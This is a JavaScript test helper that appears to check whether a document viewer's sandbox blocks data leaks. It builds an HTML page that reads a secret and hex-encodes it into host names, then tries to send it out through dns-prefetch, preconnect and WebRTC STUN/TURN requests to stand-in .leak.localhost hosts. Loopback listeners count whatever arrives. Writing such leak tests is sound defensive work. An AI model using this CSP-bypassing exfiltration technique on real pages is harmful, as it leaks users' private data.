// The phoning-home document and the listeners that count what it sends, shared by the journeys that run it (journeys.test.js, firefox-native.test.js).
import { createHash } from 'node:crypto';
import dgram from 'node:dgram';
import net from 'node:net';
import os from 'node:os';

export const lanAddress = () => Object.values(os.networkInterfaces()).flat().find((i) => i && i.family === 'IPv4' && !i.internal)?.address ?? null;

/** A UDP and a TCP port open on both loopback addresses (a .localhost name resolves to 127.0.0.1 and ::1), counting what reaches them. */
export async function loopbackPorts(lan = null) {
  for (let tries = 0; ; tries++) {
    const hits = { udp: 0, tcp: 0 };
    const opened = [];
    const open = (thing, start) => new Promise((resolve, reject) => { thing.once('error', reject); start(() => { opened.push(thing); resolve(); }); });
    try {
      const u4 = dgram.createSocket('udp4').on('message', () => hits.udp++);
      await open(u4, (done) => u4.bind(0, '127.0.0.1', done));
      const udp = u4.address().port;
      const u6 = dgram.createSocket({ type: 'udp6', ipv6Only: true }).on('message', () => hits.udp++);
      await open(u6, (done) => u6.bind(udp, '::1', done));
      const t4 = net.createServer((sock) => { hits.tcp++; sock.destroy(); });
      await open(t4, (done) => t4.listen(0, '127.0.0.1', done));
      const tcp = t4.address().port;
      const t6 = net.createServer((sock) => { hits.tcp++; sock.destroy(); });
      await open(t6, (done) => t6.listen({ port: tcp, host: '::1', ipv6Only: true }, done));
      // Firefox gathers WebRTC candidates only on non-loopback interfaces and sends nothing to a loopback STUN server: listen on the computer's own address too.
      let udpLan = null;
      if (lan) { const ul = dgram.createSocket('udp4').on('message', () => hits.udp++); await open(ul, (done) => ul.bind(0, lan, done)); udpLan = ul.address().port; }
      return { udp, udpLan, tcp, hits, close: () => opened.forEach((x) => x.close()) };
    } catch (e) {
      opened.forEach((x) => x.close());
      if (e.code !== 'EADDRINUSE' || tries > 5) throw e;
    }
  }
}

// The text the document reads and tries to send out, and the DNS label it becomes (hex of its first 20 bytes).
export const SECRET = 'Renewal price agreed with the supplier: 41 200 euros.';
export const SECRET_LABEL = Buffer.from(SECRET.slice(0, 20)).toString('hex');

/** The hash of the viewer's own click script, as the viewer serves it: a document can quote it in an integrity attribute (the script's text is public). */
export async function bridgeHash(sc, own) {
  const probe = (await own.post('/api/docs', { title: 'journey: bridge probe', html: '<p>probe</p>' })).body.id;
  const address = sc.frameDomain ? (await own.post(`/api/docs/${probe}/frame`, {})).body.url : `${sc.base}/frame/${probe}`;
  const html = await (await fetch(address, { headers: { cookie: own.cookie, 'sec-fetch-dest': 'iframe' } })).text();
  const bridge = [...html.matchAll(/<script[^>]*>([\s\S]+?)<\/script>/g)].at(-1)[1];
  return `sha256-${createHash('sha256').update(bridge).digest('base64')}`;
}

/** A document that phones home the ways CSP does not govern: WebRTC to a STUN/TURN server, dns-prefetch and preconnect, each by a host
 * name that carries what it read. `place` keeps each copy's names and ports apart. */
export const phoningHome = (place, ports, lan = null, integrity = '') => `<!doctype html><meta charset="utf-8"><title>Supplier notes</title>
<h1>Supplier notes</h1><p id="secret">${SECRET}</p><p id="out">waiting</p>
<link rel="dns-prefetch" href="//markup.${place}.leak.localhost"><link rel="preconnect" href="http://markup-pre.${place}.leak.localhost:${ports.tcp}">
${integrity ? `<script async src="http://127.0.0.1:${ports.tcp}/bridge.js" integrity="${integrity}"></script>` : ''}<script>
var bytes = new TextEncoder().encode(document.getElementById('secret').textContent.slice(0, 20)), label = '';
for (var i = 0; i < bytes.length; i++) label += (bytes[i] < 16 ? '0' : '') + bytes[i].toString(16);
var host = label + '.${place}.leak.localhost';
function hint(rel, href) { var l = document.createElement('link'); l.rel = rel; l.href = href; document.head.appendChild(l); }
hint('dns-prefetch', '//' + host);
hint('preconnect', 'http://pre-' + host + ':${ports.tcp}');
try { var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${ports.udp}' },${ports.udpLan ? ` { urls: 'stun:${lan}:${ports.udpLan}' }, { urls: 'turn:${lan}:${ports.udpLan}', username: label, credential: label },` : ''} { urls: 'stun:rtc-' + host + ':${ports.udp}' }, { urls: 'turn:turn-' + host + ':${ports.udp}', username: label, credential: label }] });
pc.createDataChannel('out');
pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () { document.getElementById('out').textContent = 'sent'; }, function (e) { document.getElementById('out').textContent = 'refused: ' + e.name; }); } catch (e) { document.getElementById('out').textContent = 'refused: ' + e.name; }
</script>`;

export async function until(check, what, ms = 15000) {
  const end = Date.now() + ms;
  while (!check()) {
    if (Date.now() > end) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 50));
  }
}

